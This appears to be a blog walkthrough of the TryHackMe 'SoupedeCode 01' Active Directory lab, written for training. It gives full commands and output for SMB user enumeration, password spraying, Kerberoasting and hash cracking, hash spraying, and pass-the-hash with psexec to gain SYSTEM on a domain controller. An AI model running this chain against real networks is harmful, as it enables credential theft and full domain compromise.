---
title: "TryHackMe SoupedeCode 01 Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-10-02 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,SoupedeCode 01,Walkthrough,Windows,ActiveDirectory]
image :
    path : /assets/img/soupedecode01/banner.png
---

- SoupedeCode 01 is a Windows Active Directory machine on TryHackMe . we enumerate domain users over SMB , password spray our way to a foothold , Kerberoast a service account , pull a backup of machine account hashes , and finally pass one of those hashes to get SYSTEM on the domain controller .

| Name       | SoupedeCode 01 |
| ---------- | -------------- |
| Level      | Easy           |
| Technology | Windows        |
| Platform   | Tryhackme      |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- the nmap scan screams domain controller , Kerberos , LDAP and SMB for `SOUPEDECODE.LOCAL` on host DC01 .

```bash
nmap -sC -sV -p- 10.201.57.141 --min-rate=4000 -oN nmap.result
```

```
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos
389/tcp  open  ldap          Active Directory LDAP (Domain: SOUPEDECODE.LOCAL)
445/tcp  open  microsoft-ds
Service Info: Host: DC01; OS: Windows
```

- i added `soupedecode.local` to my hosts file , then used a null / guest SMB session to enumerate domain SIDs and build a list of usernames .

```bash
msfconsole -q -x "use scanner/smb/smb_lookupsid; set rhosts 10.201.57.141; set SMBUser Guest; set SMBPass ''; run; exit;"
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- with a user list , the classic first move on AD is a user-as-password spray , and one account used its own name as the password .

```bash
crackmapexec smb 10.201.34.68 -u names.txt -p names.txt --no-bruteforce | grep -v FAILURE
```

```
SMB  DC01  [+] SOUPEDECODE.LOCAL\ybob317:ybob317
```

- those creds let me browse the Users share and grab the user flag from ybob317's desktop .

```bash
smbclient //10.201.34.68/Users -U 'soupedecode.local\ybob317'
smb: \ybob317\Desktop\> mget user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- as a domain user i could Kerberoast . after syncing my clock to the DC , GetUserSPNs requested the service ticket hashes .

```bash
impacket-GetUserSPNs -request soupedecode.local/ybob317 -dc-ip 10.201.34.68 -outputfile hash.txt
```

- john cracked one of the TGS hashes with rockyou .

```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

```
Password123!!   (file_svc)
```

- `file_svc` had access to a `backup` share , which held a `backup_extract.txt` full of machine account NTLM hashes . i sprayed every one of those hashes across the domain , and the `FileServer$` machine account came back as a local admin on the DC .

```bash
crackmapexec smb 10.201.34.68 -u extracted_users.txt -H extracted_hashes.txt -d soupedecode.local --continue-on-success
```

```
SMB  DC01  [+] soupedecode.local\FileServer$:e41da7e79a4c76dbd9cf79d1cb325559 (Pwn3d!)
```

- a machine account with admin rights is as good as it gets , so i passed that hash with psexec to land a SYSTEM shell on the domain controller and read the root flag .

```bash
impacket-psexec 'soupedecode.local/FileServer$'@10.201.34.68 -hashes 'aad3b435b51404eeaad3b435b51404ee:e41da7e79a4c76dbd9cf79d1cb325559'
```

![](/assets/img/soupedecode01/20250825151040.png)

```
C:\Users\Administrator\Desktop> type root.txt
```

- SoupedeCode 01 is a brilliant AD primer , it walks you through SMB enumeration , user-as-password spraying , Kerberoasting , and finally pass-the-hash with a machine account for full domain compromise .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
